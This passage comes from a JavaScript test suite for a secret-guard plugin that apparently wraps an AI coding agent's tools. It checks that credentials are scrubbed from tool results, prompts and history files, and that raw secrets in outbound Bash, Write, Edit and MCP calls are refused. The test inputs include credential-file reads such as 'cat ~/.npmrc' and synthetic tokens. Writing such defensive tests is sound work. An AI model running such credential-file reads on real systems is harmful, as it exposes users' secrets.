  const result = await read($, { tool: 'Read', file_path: { unexpected: true } }, async () => ({ text: 'ok' }));
  assert.equal(result.text, 'ok');
});
await test('prose mentions pass and journal mention-allowed without command text', async () => {
  const command = 'echo "the .npmrc file is documented in the README"';
  const result = await bash($, { tool: 'Bash', command }, async () => ({ text: 'ok' }));
  assert.equal(result.text, 'ok');
  const journal = [...journalSnapshot().values()].join('\n');
  assert(journal.includes('mention-allowed'));
  assert.equal(journal.includes(command) || journal.includes('.npmrc'), false);
});
await test('secret-file warning option off remains fail-open and journals policy-disabled', async () => {
  configure({ secretFileReadWarnings: false });
  const result = await bash($, { tool: 'Bash', command: 'cat ~/.npmrc' }, async () => ({ text: 'ok' }));
  assert.equal(result.text, 'ok');
  assert([...journalSnapshot().values()].some((value) => value.includes('policy-disabled')));
  configure({});
});
await test('journal builder permits fixed enums and identifiers only', async () => {
  const event = await buildEvent(journalHostFor($), { surface: 'bash', action: 'would-block', ruleId: 'guarded-path-read', pathClass: 'npm-config', commandClass: 'bash', toolUseId: 'tool-safe', command: 'cat fixture-secret-path', arbitrarySecretKey: 'fixture-secret-value' });
  assert.deepEqual(Object.keys(event).sort(), ['action', 'at', 'commandClass', 'count', 'pathClass', 'project', 'ruleId', 'sessionId', 'surface', 'toolUseId', 'version'].sort());
  assert.equal(JSON.stringify(event).includes('fixture-secret'), false);
});
await test('journal uses distinct append-only session files for concurrent sessions', async () => {
  const runtime = (id) => ({ ...$, session: { ...$.session, id: async () => id } });
  await Promise.all([
    appendEvent(journalHostFor(runtime('session-a')), { surface: 'bash', action: 'evaluated', ruleId: 'guarded-path-read', commandClass: 'bash' }),
    appendEvent(journalHostFor(runtime('session-b')), { surface: 'read', action: 'evaluated', ruleId: 'guarded-path-read', commandClass: 'read' }),
  ]);
  const paths = [...journalSnapshot().keys()].filter((path) => /session-[ab]\.ndjson$/.test(path));
  assert.equal(paths.length, 2);
  assert(paths.every((path) => journalSnapshot().get(path).trim().split('\n').length === 1));
});
await test('journal deduplicates correlated hits and a write failure stays fail-open', async () => {
  const journalPath = `/tmp/home/.local/state/wt-secret-guard/journal/${sessionId}.ndjson`;
  const before = journalSnapshot().get(journalPath)?.split('\n').length ?? 0;
  const fields = { surface: 'bash', action: 'would-block', ruleId: 'guarded-path-read', commandClass: 'bash', dedupeKey: 'same-hit' };
  assert.equal(await appendEvent(journalHostFor($), fields), true);
  assert.equal(await appendEvent(journalHostFor($), fields), false);
  const after = journalSnapshot().get(journalPath).split('\n').length;
  assert.equal(after, before + 1);
  const failing = { ...$, process: { run: async () => { throw new Error('fixture write failure'); } } };
  assert.equal(await appendEvent(journalHostFor(failing), { surface: 'read', action: 'evaluated', ruleId: 'guarded-path-read', commandClass: 'read' }), false);
});
await test('disposition ledger and aggregates make promotion queries measurable', async () => {
  await recordDisposition(journalHostFor($), { toolUseId: 'tool-safe' }, 'true-positive');
  const events = [
    { action: 'evaluated', project: 'one', at: '2026-08-01T00:00:00.000Z' },
    { action: 'would-block', project: 'one', at: '2026-08-01T00:00:00.000Z' },
  ];
  const dispositions = [{ disposition: 'true-positive' }];
  assert.deepEqual(deriveAggregates(events, dispositions), { evaluations: 1, hits: 1, reviewed: 1, falsePositives: 0, projects: 1, falsePositiveRate: 0 });
  assert.equal(promotionStatus(events, dispositions, Date.parse('2026-09-22T00:00:00.000Z')).measurable, false);
  assert([...journalSnapshot().entries()].some(([path, text]) => path.includes('.dispositions.ndjson') && text.includes('true-positive')));
});
await test('mechanical journal scan contains no fixture values, paths, commands, argument keys, or tool names', async () => {
  const journal = [...journalSnapshot().values()].join('\n');
  for (const forbidden of ['fixture-secret-value', '/tmp/.env', 'cat ~/.npmrc', 'file_path', 'notebook_path', 'Bash', 'Read', 'NotebookRead']) assert.equal(journal.includes(forbidden), false, forbidden);
});
await test('journal rejects open enums and invalid dispositions and supports HOME fallback', async () => {
  await assert.rejects(buildEvent(journalHostFor($), { surface: 'raw-tool-name', action: 'evaluated' }), /invalid journal event/);
  await assert.rejects(recordDisposition(journalHostFor($), {}, 'maybe'), /invalid disposition/);
  const homeOnly = { ...$, env: { get: async (name) => name === 'HOME' ? '/tmp/home' : undefined }, session: { ...$.session, id: async () => 'home-session' } };
  assert.equal(await appendEvent(journalHostFor(homeOnly), { surface: 'bash', action: 'evaluated', kinds: ['github-classic', 4, 'NOT VALID'], count: 2, ruleId: 'guarded-path-read', commandClass: 'bash' }), true);
  assert([...journalSnapshot().keys()].some((path) => path === '/tmp/home/.local/state/wt-secret-guard/journal/home-session.ndjson'));
  assert.equal(deriveAggregates([{ action: 'evaluated', project: 'one' }]).falsePositiveRate, 0);
});
await test('promotion query requires duration, volume, projects, all governed tools and zero recent false positives', async () => {
  const started = '2026-08-01T00:00:00.000Z';
  const events = Array.from({ length: 200 }, (_, index) => ({ action: 'evaluated', surface: ['bash', 'read', 'notebook-read'][index % 3], project: ['one', 'two', 'three'][index % 3], at: started }));
  events.push({ action: 'would-block', surface: 'bash', project: 'one', at: started });
  const now = Date.parse('2026-09-22T00:00:00.000Z');
  const status = promotionStatus(events, [{ disposition: 'true-positive', at: '2026-09-01T00:00:00.000Z' }], now);
  assert.equal(status.measurable, true);
  assert.equal(status.allGovernedTools, true);
  assert.equal(promotionStatus(events, [{ disposition: 'false-positive', at: '2026-09-20T00:00:00.000Z' }], now).measurable, false);
});
await test('prompt planner covers CRLF, primitive JSON, malformed JSON and long-token masking', async () => {
  const text = `${JSON.stringify({ display: 'raw', count: 1, active: true })}\r\n`;
  const changes = locateReplacements(text, [{ raw: 'raw', token: 'x' }], 'history');
  assert.equal(changes.length, 1);
  assert.equal(changes[0].replacement, 'x**');
  assert.deepEqual(locateReplacements(text, [{ raw: 'raw', token: 'secret:fixture#toolong' }], 'history').map((change) => change.replacement), ['***']);
  assert.throws(() => locateReplacements('{"display":"unterminated}', [{ raw: 'x', token: 'y' }], 'history'), /unterminated/i);
  assert.throws(() => locateReplacements('{"display" "x"}', [], 'history'), /property name|invalid JSON object/);
});
await test('reference runtime handles host text objects, invalid text and empty resolver output', async () => {
  const objectRuntime = { ...$, fs: { ...$.fs, read: async () => ({ text: 'object-file-secret' }) } };
  assert.match((await rewriteReferences(referenceHostFor(objectRuntime), 'echo secret:file:/tmp/object')).command, /base64 --decode/);
  const invalidRuntime = { ...$, fs: { ...$.fs, read: async () => ({ bytes: true }) } };
  assert.equal((await rewriteReferences(referenceHostFor(invalidRuntime), 'echo secret:file:/tmp/object')).command, 'echo secret:file:/tmp/object');
  assert.equal((await rewriteReferences(referenceHostFor(objectRuntime), 'echo secret:file:/tmp/object#9')).command, 'echo secret:file:/tmp/object#9');
  const emptyResolver = { ...$, process: { run: async () => ({ exitCode: 7, stdout: '' }) } };
  // Its own item: a failed prefetch is remembered for the session (V19), so a shared reference would
  // make the next test's SUCCESS assertion read a cached failure instead of calling the resolver.
  assert.equal((await resolveReference(emptyResolver, 'op://vault/empty-resolver/field')).token, null);
});
await test('destructuring defaults named like credentials pass through tool results', async () => {
  const source = 'const { kind, value, secret = value } = result;';
  assert.equal((await call('git diff', source)).text, source);
});
await test('object literal assignment expressions named like credentials pass through tool results', async () => {
  const source = 'const options = { token: token = fallback };';
  assert.equal((await call('cat options.js', source)).text, source);
});
await test('function parameter defaults named like credentials pass through tool results', async () => {
  const source = 'function connect(password = fallback) { return password; }';
  assert.equal((await call('git diff', source)).text, source);
});
await test('short genuine credential assignments in command output remain scrubbed', async () => {
  const result = await call('print-config', 'password = hunter2');
  assert.equal(result.text.includes('hunter2'), false, 'genuine short password reached the tool result');
  assert.match(result.text, /secret:assignment#/);
});
await test('an assignment nested in shell quotes is scrubbed without consuming its closing quote', async () => {
  const value = 'synthetic-fixture-value-quote-lock';
  const input = `printf "%s" "password=${value}"`;
  const result = await call('print-command', input);
  assert.equal(result.text.includes(value), false);
  // The capture is the value, so the key stays: the over-wide capture case.
  assert.match(result.text, /printf "%s" "\w+=secret:assignment#[a-f0-9]{6}"/);
});
await test('source-looking prefixes do not exempt a later credential assignment on the same line', async () => {
  const credentialValue = 'hunter2realcredential';
  const mixedLines = [
    `const harmless = true; secret=${credentialValue}`,
    `let harmless = true; secret=${credentialValue}`,
    `var harmless = true; secret=${credentialValue}`,
    `type Harmless = string; secret=${credentialValue}`,
    `interface Harmless {}; secret=${credentialValue}`,
    `function harmless() {}; secret=${credentialValue}`,
    `class Harmless {}; secret=${credentialValue}`,
    `import harmless from 'harmless'; secret=${credentialValue}`,
    `export const harmless = true; secret=${credentialValue}`,
    `default function harmless() {}; secret=${credentialValue}`,
    `+ const harmless = true; secret=${credentialValue}`,
    `log(harmless); (secret=${credentialValue})`,
    `log({ harmless: true }); { secret=${credentialValue} }`,
  ];
  for (const line of mixedLines) {
    const result = await call('git diff', line);
    assert.equal(result.text.includes(credentialValue), false, `credential survived mixed source line: ${line}`);
  }
});
const exportedCredentials = [
  ['NAME_SECRET', 'export-secret-value'],
  ['NAME_TOKEN', 'export-token-value'],
  ['NAME_KEY', 'export-key-value'],
];
const exportedCredentialLine = ([name, value], prefix = '') => `${prefix}export ${name}=${value}`;
await test('exported credential assignments are scrubbed from tool results', async () => {
  const output = exportedCredentials.map((credential) => exportedCredentialLine(credential)).join('\n');
  const result = await call('print-config', output);
  for (const [, value] of exportedCredentials) assert.equal(result.text.includes(value), false, `${value} reached the tool result`);
  assert.match(result.text, /secret:environment-dump#/);
});
await test('exported credential assignments are scrubbed from inbound messages', async () => {
  assert(receive, 'session.receive hook was not registered');
  const input = { origin: { kind: 'peer' }, text: exportedCredentials.map((credential) => exportedCredentialLine(credential)).join('\n') };
  const received = [];
  await receive($, input, async (event) => { received.push(event); return { queued: true }; });
  for (const [, value] of exportedCredentials) assert.equal(received[0].text.includes(value), false, `${value} reached the session`);
});
await test('indented and diff-prefixed exported credentials are scrubbed', async () => {
  const prefixes = ['  ', '+'];
  const output = prefixes.flatMap((prefix) => exportedCredentials.map((credential) => exportedCredentialLine(credential, prefix))).join('\n');
  const result = await call('git diff', output);
  for (const [, value] of exportedCredentials) assert.equal(result.text.includes(value), false, `${value} survived an indented or diff-prefixed export`);
});
await test('exported source declarations pass while an exported credential is scrubbed', async () => {
  const source = 'export const SECRET_KEY = x\nexport let API_TOKEN = y';
  const credentialValue = 'control-secret-value';
  const result = await call('git diff', `${source}\nexport NAME_SECRET=${credentialValue}`);
  assert.equal(result.text.includes(credentialValue), false, 'exported credential control did not match');
  assert.equal(result.text.includes(source), true, 'exported source declaration control matched');
});
await test('allow-list', async () => { const input = '0123456789abcdef0123456789abcdef01234567 123e4567-e89b-12d3-a456-426614174000 secret:github#abcdef'; const result = await call('cat fixture.txt', input); assert.equal(result.text, input); });
await test('a long high-entropy run that no detector holds adds no note to a tool result or a prompt', async () => {
  const path = '/home/someone/projects/wt-suite/plugins/wt-secret-guard/hooks/fixtures/Kq7Zx2';
  const snake = 'hub_greens_from_gate_and_runner_mechanics_v2';
  const input = `see ${path} and ${snake}`;
  const result = await call('cat notes.txt', input);
  assert.equal(result.text, input, 'a tool result with nothing held was changed');
  let received;
  await prompt($, { text: input, source: 'user' }, async (event) => { received = event; return {}; });
  assert.equal(received.text, input, 'a prompt with nothing held was changed');
  assert.equal(received.context, undefined, 'a prompt with nothing held gained context');
});
await test('UUID Exa API key in a provider client constructor is scrubbed', async () => { const result = await call('node app.mjs', `const client = new Exa("${exa}");`); assert.equal(result.text.includes(exa), false, 'Exa UUID API key reached the tool result'); assert.match(result.text, /secret:credential-uuid#/); });
await test('bare UUID in a plain log line stays untouched', async () => { const input = `run id ${exa} completed`; const result = await call('cat run.log', input); assert.equal(result.text, input); });
await test('Brave API key shape is scrubbed', async () => { const result = await call('env', `BRAVE_API_KEY=${brave}`); assert.equal(result.text.includes(brave), false, 'Brave API key reached the tool result'); assert.match(result.text, /secret:brave-api-key#/); });
await sweep('logs contain no secret value', async () => { for (const value of [github, aws, "file-secret value with ' quote", 'second-file-secret', 'read-result-secret', 'mcp-result-secret']) assert(logs.every((line) => !line.includes(value))); });
await sweep('detection table in the store carries tokens, kinds and salted hashes, never values', async () => { await call('env', `GITHUB_TOKEN=${github}\nAWS_ACCESS_KEY_ID=${aws}`); const publication = calls.filter((call) => call.capability === 'store.set' && call.key === 'detections').at(-1); assert(publication); const table = publication.value; const text = JSON.stringify(table); assert.equal(table.version, 1); assert(table.entries.length >= 2); assert(table.entries.every((entry) => entry.kind && /^secret:/.test(entry.token) && /^[a-f0-9]{64}$/.test(entry.sha256))); assert(!text.includes(github) && !text.includes(aws)); const saltWrite = calls.find((call) => call.capability === 'store.set' && call.key === 'salt'); assert(saltWrite); assert.equal(sha256(`${saltWrite.value}:${github}`), table.entries.find((entry) => entry.kind === 'github-classic').sha256); assert.notEqual(sha256(github), table.entries.find((entry) => entry.kind === 'github-classic').sha256); });
await sweep('persistent store never carries a value; tokens only under the detections key', async () => { const writes = calls.filter((call) => call.capability === 'store.set'); assert(writes.length >= 3); for (const value of [github, aws, "file-secret value with ' quote", 'second-file-secret', 'read-result-secret', 'mcp-result-secret']) assert(writes.every((call) => !JSON.stringify(call.value).includes(value))); assert(writes.filter((call) => call.key !== 'detections').every((call) => !JSON.stringify(call.value).includes('secret:'))); });
await test('op resolver runs the configured binary and logs a fixed counts-only line when it fails', async () => { const { configure } = await import('./hooks.js'); configure({ opBinary: 'op.exe' }); const before = calls.length; await bash($, { tool: 'Bash', command: 'echo op://Private/item/pw2' }, async () => ({ text: 'x' })); const run = calls.slice(before).find((call) => call.capability === 'process.run' && call.argv[0] === 'op.exe'); assert(run); const failing = { ...$, process: { run: async () => { const e = new Error('spawn op ENOENT'); e.code = 'ENOENT'; throw e; } } }; const r = await resolveReference(failing, 'op://v/i/f'); assert.equal(r.token, null); assert(logs.some((line) => line === 'wt-secret-guard: op resolve failed to start (1 reference)')); assert(logs.every((line) => !line.includes('op-fake-value'))); configure({}); });
await test('op resolver returns a token, never its value', async () => { const result = await resolveReference($, 'op://vault/item/field'); assert.match(result.token, /^secret:onepassword#/); assert(!JSON.stringify(result).includes('op-fake-value')); assert.equal(testState().get(result.token).value, 'op-fake-value'); });
await test('a scrubbed prompt carries the redaction note as context and keeps its text free of the note', async () => {
  const value = 'pass' + 'word=' + 'Zq81' + 'wLx9' + 'Pm42';
  let received;
  await prompt($, { text: `login with ${value}`, source: 'user' }, async (event) => { received = event; return {}; });
  assert(!received.text.includes(value));
  assert(!received.text.includes('REDACTION TOKEN'));
  assert.deepEqual(received.context, [(await import('./hooks.js')).REDACTION_NOTE]);
});
await test('a scrubbed tool result explains its tokens; an untouched one gets no note', async () => {
  const value = 'tok' + 'en=' + 'Hy72' + 'kQp1' + 'Vn38';
  // The host renders an answered call from its result, never from a hook's `text`: the note goes in `context`.
  const scrubbed = await call('x', `out ${value}`);
  assert.match((scrubbed.context ?? []).join('\n'), /REDACTION TOKEN/);
  assert.doesNotMatch(scrubbed.text, /REDACTION TOKEN/);
  const clean = await call('x', 'nothing sensitive here');
  assert.doesNotMatch(JSON.stringify(clean), /REDACTION TOKEN/);
});
await test('plain prompt reaches next exactly once and preserves its outcome', async () => {
  const input = { text: 'continue', source: 'user' };
  const outcome = { context: ['downstream context'] };
  const received = [];
  const result = await prompt($, input, async (event) => { received.push(event); return outcome; });
  assert.deepEqual(received, [input]);
  assert.equal(result, outcome);
});
await test('prompt secrets are scrubbed before forwarding and downstream drops survive', async () => {
  const input = { text: `paste ${github}`, source: 'user' };
  const outcome = { drop: 'downstream policy' };
  const received = [];
  const result = await prompt($, input, async (event) => { received.push(event); return outcome; });
  assert.equal(received.length, 1);
  assert(!JSON.stringify(received[0]).includes(github));
  assert.match(received[0].text, /secret:github-classic#/);
  assert.equal(received[0].source, 'user');
  assert.equal(input.text, `paste ${github}`);
  assert.equal(result, outcome);
});
await test('email masking is off by default in prompts and tool results', async () => {
  configure({});
  const email = 'alice@internal.test';
  let received;
  await prompt($, { text: `contact ${email}` }, async (event) => { received = event; return {}; });
  const result = await read($, { tool: 'Read' }, async () => ({ text: `owner ${email}` }));
  assert(received.text.includes(email));
  assert(result.text.includes(email));
});
await test('email masking option covers prompts and tool results', async () => {
  configure({ maskEmails: true });
  const email = 'bob@internal.test';
  let received;
  await prompt($, { text: `contact ${email}` }, async (event) => { received = event; return {}; });
  const result = await read($, { tool: 'Read' }, async () => ({ text: `owner ${email}` }));
  assert(!received.text.includes(email));
  assert.match(received.text, /secret:email#/);
  assert(!result.text.includes(email));
  assert.match(result.text, /secret:email#/);
  configure({});
  let unmasked;
  await prompt($, { text: `contact ${email}` }, async (event) => { unmasked = event; return {}; });
  assert(unmasked.text.includes(email));
});
await test('IP masking is off by default in prompts and tool results', async () => {
  configure({});
  const ip = '8.8.4.4';
  const ipv6 = '2001:4860:4860::8888';
  let received;
  await prompt($, { text: `connect to ${ip}` }, async (event) => { received = event; return {}; });
  const result = await read($, { tool: 'Read' }, async () => ({ text: `peers ${ip} and ${ipv6}` }));
  assert(received.text.includes(ip));
  assert(result.text.includes(ip));
  assert(result.text.includes(ipv6));
});
await test('IP masking option covers prompts and tool results', async () => {
  configure({ maskIpAddresses: true });
  const ip = '8.8.4.4';
  const ipv6 = '2001:4860:4860::8888';
  let received;
  await prompt($, { text: `connect to ${ip}` }, async (event) => { received = event; return {}; });
  const result = await read($, { tool: 'Read' }, async () => ({ text: `peers ${ip} and ${ipv6}` }));
  assert(!received.text.includes(ip));
  assert.match(received.text, /secret:ip-address#/);
  assert(!result.text.includes(ip));
  assert(!result.text.includes(ipv6));
  assert.match(result.text, /secret:ip-address#/);
  configure({});
  let unmasked;
  await prompt($, { text: `connect to ${ip}` }, async (event) => { unmasked = event; return {}; });
  assert(unmasked.text.includes(ip));
});
await test('prompt storage rewrites history display and nested pasted contents without changing unrelated lines or mode', async () => {
  const raw = `ghp_${'h'.repeat(36)}`;
  const unrelated = '{"display":"leave this byte-for-byte","pastedContents":{},"timestamp":1}';
  setFile(historyPath, `${unrelated}\n${JSON.stringify({ display: `paste ${raw}`, pastedContents: { one: raw, nested: [raw] }, timestamp: 2 })}\n`);
  const original = { ...getFile(historyPath) };
  let received;
  await prompt($, { text: `paste ${raw}`, origin: { kind: 'composer' }, wait: false }, async (event) => { received = event; return {}; });
  const stored = getFile(historyPath);
  const lines = stored.text.trimEnd().split('\n');
  assert.equal(lines[0], unrelated);
  assert.equal(stored.text.includes(raw), false);
  assert.equal(stored.mode, 0o600);
  assert.equal(stored.inode, original.inode);
  assert.equal(Buffer.byteLength(stored.text), Buffer.byteLength(original.text));
  const token = received.text.match(/secret:github-classic#[a-f0-9]+/)[0];
  assert.equal((stored.text.match(new RegExp(token, 'g')) ?? []).length, 3);
  const masked = original.text.split(raw).join(token.padEnd(raw.length, '*'));
  assert.equal(stored.text, masked);
});
await test('concurrent history appends survive every in-place overwrite byte-identical', async () => {
  const raw = `ghp_${'c'.repeat(36)}`;
  const original = `${JSON.stringify({ display: raw, pastedContents: { again: raw } })}\n`;
  const appended = '{"display":"concurrent one","timestamp":11}\n{"display":"concurrent two","timestamp":12}\n';
  setFile(historyPath, original);
  onBeforeWrite = async (path) => { getFile(path).text += appended; onBeforeWrite = undefined; };
  await prompt($, { text: raw, origin: { kind: 'composer' }, wait: false }, async () => ({}));
  const stored = getFile(historyPath).text;
  assert.equal(stored.endsWith(appended), true);
  assert.equal(stored.includes(raw), false);
  assert.equal(Buffer.byteLength(stored), Buffer.byteLength(original) + Buffer.byteLength(appended));
});
await test('prompt storage locates the JSON-escaped secret and leaves valid same-length JSON', async () => {
  const raw = '-----BEGIN PRIVATE KEY-----\nline-one\nline-two\n-----END PRIVATE KEY-----';
  const original = `${JSON.stringify({ display: raw, pastedContents: {} })}\n`;
  setFile(historyPath, original);
  await prompt($, { text: raw, origin: { kind: 'composer' }, wait: false }, async () => ({}));
  const stored = getFile(historyPath).text;
  assert.equal(Buffer.byteLength(stored), Buffer.byteLength(original));
  assert.equal(stored.includes(JSON.stringify(raw).slice(1, -1)), false);
  assert.doesNotThrow(() => JSON.parse(stored.trimEnd()));
});
await test('not-found prompt storage warns exactly once without revealing the secret', async () => {
  const raw = `ghp_${'n'.repeat(36)}`;
  files.delete(historyPath);
  files.delete(transcriptPath);
  const beforeLogs = logs.length;
  await prompt($, { text: raw, origin: { kind: 'sdk' }, wait: false }, async () => ({}));
  await prompt($, { text: raw, origin: { kind: 'sdk' }, wait: false }, async () => ({}));
  const notices = logs.slice(beforeLogs).filter((line) => line.includes('prompt storage'));
  assert.equal(notices.length, 1);
  assert.equal(notices.some((line) => line.includes(raw)), false);
});
await test('malformed prompt history is left untouched and does not repeat the storage notice', async () => {
  const raw = `ghp_${'m'.repeat(36)}`;
  const original = `${JSON.stringify({ display: raw, pastedContents: {} })}\nnot-json\n`;
  // The storage notice has already been shown once in this process (for another value), whichever cases ran before.
  files.delete(historyPath);
  files.delete(transcriptPath);
  await prompt($, { text: `ghp_${'w'.repeat(36)}`, origin: { kind: 'sdk' }, wait: false }, async () => ({}));
  setFile(historyPath, original);
  const beforeLogs = logs.length;
  await prompt($, { text: raw, origin: { kind: 'composer' }, wait: false }, async () => ({}));
  assert.equal(getFile(historyPath).text, original);
  const notices = logs.slice(beforeLogs).filter((line) => line.includes('prompt storage'));
  assert.equal(notices.length, 0);
});
await sweep('compare-then-write mismatch writes nothing and keeps one secret-free notice', async () => {
  const raw = `ghp_${'x'.repeat(36)}`;
  const changed = `ghp_${'y'.repeat(36)}`;
  setFile(historyPath, `${JSON.stringify({ display: raw, pastedContents: {} })}\n`);
  const writesBefore = calls.filter((call) => call.capability === 'process.run' && call.argv.some((part) => String(part).startsWith('of='))).length;
  onBeforeCompare = async (path) => { getFile(path).text = getFile(path).text.replace(raw, () => changed); onBeforeCompare = undefined; };
  await prompt($, { text: raw, origin: { kind: 'composer' }, wait: false }, async () => ({}));
  const writesAfter = calls.filter((call) => call.capability === 'process.run' && call.argv.some((part) => String(part).startsWith('of='))).length;
  assert.equal(writesAfter, writesBefore);
  assert.equal(getFile(historyPath).text.includes(changed), true);
  const notices = logs.filter((line) => line.includes('prompt storage'));
  assert.equal(notices.length, 1);
  assert.equal(notices.some((line) => line.includes(raw) || line.includes(changed)), false);
});
await test('history rewrite retries inside a bounded clock window when the record is initially absent', async () => {
  const raw = `ghp_${'r'.repeat(36)}`;
  files.delete(historyPath);
  let sleeps = 0;
  onSleep = async () => { sleeps += 1; setFile(historyPath, `${JSON.stringify({ display: raw, pastedContents: {} })}\n`); onSleep = undefined; };
  await prompt($, { text: raw, origin: { kind: 'composer' }, wait: false }, async () => ({}));
  assert.equal(sleeps, 1);
  assert.equal(getFile(historyPath).text.includes(raw), false);
});
await test('prompt storage falls back from CLAUDE_CONFIG_DIR to HOME dot-claude', async () => {
  const raw = `ghp_${'d'.repeat(36)}`;
  const defaultHistory = '/tmp/home/.claude/history.jsonl';
  setFile(defaultHistory, `${JSON.stringify({ display: raw, pastedContents: {} })}\n`);
  const homeOnly = { ...$, env: { get: async (name) => name === 'HOME' ? '/tmp/home' : undefined } };
  await prompt(homeOnly, { text: raw, origin: { kind: 'composer' }, wait: false }, async () => ({}));
  assert.equal(getFile(defaultHistory).text.includes(raw), false);
});
await test('sdk prompt storage rewrites an enqueue record written after prompt forwarding', async () => {
  const raw = `ghp_${'q'.repeat(36)}`;
  const unrelated = '{"type":"system","content":"unchanged","uuid":"one"}';
  files.delete(historyPath);
  files.delete(transcriptPath);
  let original;
  await prompt($, { text: `use ${raw}`, origin: { kind: 'sdk' }, wait: false }, async () => {
    setFile(transcriptPath, `${unrelated}\n${JSON.stringify({ type: 'queue-operation', operation: 'enqueue', content: `use ${raw}`, uuid: 'two' })}\n`);
    original = { ...getFile(transcriptPath) };
    return {};
  });
  const stored = getFile(transcriptPath);
  assert.equal(stored.text.trimEnd().split('\n')[0], unrelated);
  assert.equal(stored.text.includes(raw), false);
  assert.equal(stored.mode, 0o600);
  assert.equal(stored.inode, original.inode);
  assert.equal(Buffer.byteLength(stored.text), Buffer.byteLength(original.text));
  assert.match(stored.text, /secret:github-classic#/);
});
await test('queue-operation targeting is independent of prompt origin and retries a late enqueue', async () => {
  const raw = `ghp_${'z'.repeat(36)}`;
  files.delete(historyPath);
  setFile(transcriptPath, `${JSON.stringify({ type: 'queue-operation', operation: 'dequeue', content: '' })}\n`);
  let sleeps = 0;
  onSleep = async () => {
    sleeps += 1;
    if (sleeps === 2) {
      getFile(transcriptPath).text += `${JSON.stringify({ type: 'queue-operation', operation: 'enqueue', content: `use ${raw}` })}\n`;
      onSleep = undefined;
    }
  };
  await prompt($, { text: `use ${raw}`, origin: { kind: 'bridge' }, wait: false }, async () => ({}));
  assert.equal(sleeps, 2);
  assert.equal(getFile(transcriptPath).text.includes(raw), false);
  assert.match(getFile(transcriptPath).text, /secret:github-classic#/);
});
// Arbiter lock (2026-09-21): the narrowing is per STATEMENT, not per line. A declaration that follows a
// semicolon is still source code and stays exempt — the first version of the fix detected it, which
// makes the guard rewrite ordinary multi-statement lines (measured on the repo corpus: two such lines in
// a test file). The value is built by concatenation so this file carries no literal credential.
await test('a declaration after a semicolon stays exempt; a bare assignment after one is caught', async () => {
  const value = 'hunter2' + 'realcredential9Xq';
  // The declaration passes a NAME: a quoted literal is never exempt, keyword or not (V35).
  const declaration = `const dir = '/tmp'; const token = fallbackToken`;
  const kept = await call('git diff', declaration);
  assert.equal(kept.text, declaration, 'a declaration statement after a semicolon was rewritten');
  const attack = `const harmless = true; token = '${value}'`;
  const scrubbed = await call('git diff', attack);
  assert.equal(scrubbed.text.includes(value), false, 'a bare assignment after a semicolon survived');
});
await test('raw outbound values are refused on every governed tool without calling next', async () => {
  const raw = `ghp_${'o'.repeat(36)}`;
  const cases = [
    ['Bash', { command: `printf %s ${raw}` }],
    ['Write', { file_path: '/tmp/outbound.txt', content: raw }],
    ['Edit', { file_path: '/tmp/outbound.txt', old_string: 'old', new_string: raw }],
    ['NotebookEdit', { notebook_path: '/tmp/outbound.ipynb', new_source: raw }],
    ['mcp', { tool: 'mcp__fixture__send', payload: { api_key: raw } }],
  ];
  for (const [name, fields] of cases) {
    const hook = name === 'mcp' ? mcp : hookForTool(name);
    assert(hook, `${name} outbound guard was not registered`);
    let called = false;
    const result = await hook($, { tool: name, tool_use_id: `outbound-${name}`, ...fields }, async () => { called = true; return { text: 'sent' }; });
    assert.equal(called, false, `${name} reached next`);
    assert.match(result.deny, /refused/i);
    assert.equal(result.deny.includes(raw), false);
  }
});
await test('field-aware outbound classification catches credential UUIDs but not bare run ids', async () => {
  const rawUuid = '123e4567-e89b-12d3-a456-426614174111';
  let callsToNext = 0;
  const denied = await mcp($, { tool: 'mcp__fixture__send', tool_use_id: 'uuid-key', payload: { api_key: rawUuid } }, async () => { callsToNext += 1; return {}; });
  assert.match(denied.deny, /refused/i);
  const clean = { tool: 'mcp__fixture__send', tool_use_id: 'uuid-run', payload: { run_id: '123e4567-e89b-12d3-a456-426614174222' } };
  await mcp($, clean, async (event) => { callsToNext += 1; assert.deepEqual(event, clean); return { text: 'ok' }; });
  assert.equal(callsToNext, 1);
});
await test('outbound fixture canonicalization and unsupported-tool branches fail closed', async () => {
  const raw = `ghp_${'k'.repeat(36)}`;
  const event = { tool: 'Write', file_path: 'C:\\plugin\\hooks\\fixtures\\case.txt', content: raw };
  assert.deepEqual(await classifyOutbound({ pluginRoot: async () => undefined, fsStat: async () => ({}) }, event), { surface: 'write', findings: [{ kind: 'github-classic', value: raw, path: ['content'], index: 0 }] });
  assert((await classifyOutbound({ pluginRoot: async () => 'C:\\plugin', fsStat: async () => { throw new Error('unresolved'); } }, event)).findings.length > 0);
  for (const key of ['resolvedPath', 'realPath', 'path']) {
    const host = { pluginRoot: async () => 'C:\\plugin', fsStat: async (path) => ({ [key]: path }) };
    assert((await classifyOutbound(host, event)).findings.length > 0, key);
  }
  const fallback = { pluginRoot: async () => 'C:\\plugin\\', fsStat: async () => ({}) };
  assert((await classifyOutbound(fallback, event)).findings.length > 0);
  assert.deepEqual(await classifyOutbound(fallback, { tool: 'Read', file_path: '/tmp/x' }), { surface: null, findings: [] });
  assert.deepEqual(await classifyOutbound(fallback, {}), { surface: null, findings: [] });
});
await test('reference-shaped outbound values and clean controls pass byte-identically', async () => {
  const cases = [
    ['Bash', { tool: 'Bash', command: 'export GH_TOKEN=op://Private/item/token' }],
    ['Write', { tool: 'Write', file_path: '/tmp/ref.txt', content: 'secret:file:/tmp/wt-env/GH_TOKEN' }],
    ['Edit', { tool: 'Edit', file_path: '/tmp/ref.txt', old_string: 'old', new_string: '${GH_TOKEN}' }],
    ['NotebookEdit', { tool: 'NotebookEdit', notebook_path: '/tmp/ref.ipynb', new_source: 'clean text' }],
  ];
  for (const [name, event] of cases) {
    const hook = hookForTool(name);
    assert(hook, `${name} outbound guard was not registered`);
    let received;
    await hook($, event, async (forwarded) => { received = forwarded; return { text: 'ok' }; });
    if (name !== 'Bash') assert.deepEqual(received, event);
  }
});
await test('R1 reference spans do not exempt adjacent raw assignments', async () => {
  for (const content of ['token: hunter2 ${_}', 'export DB_SECRET=hunter2 ${HOME}']) {
    const result = await classifyOutbound({}, { tool: 'Write', file_path: '/tmp/out', content });
    assert(result.findings.some((finding) => finding.value.includes('hunter2')), `raw assignment survived beside reference: ${content}`);
  }
});
await test('D8 fixture paths receive no outbound allowance', async () => {
  const raw = `ghp_${'f'.repeat(36)}`;
  const fixture = '/opt/wt-secret-guard/hooks/fixtures/outbound.txt';
  const runtime = {
    ...$,
    env: { get: async (name) => ({ CLAUDE_CONFIG_DIR: configDir, HOME: '/tmp/home', CLAUDE_PLUGIN_ROOT: '/opt/wt-secret-guard' })[name] },
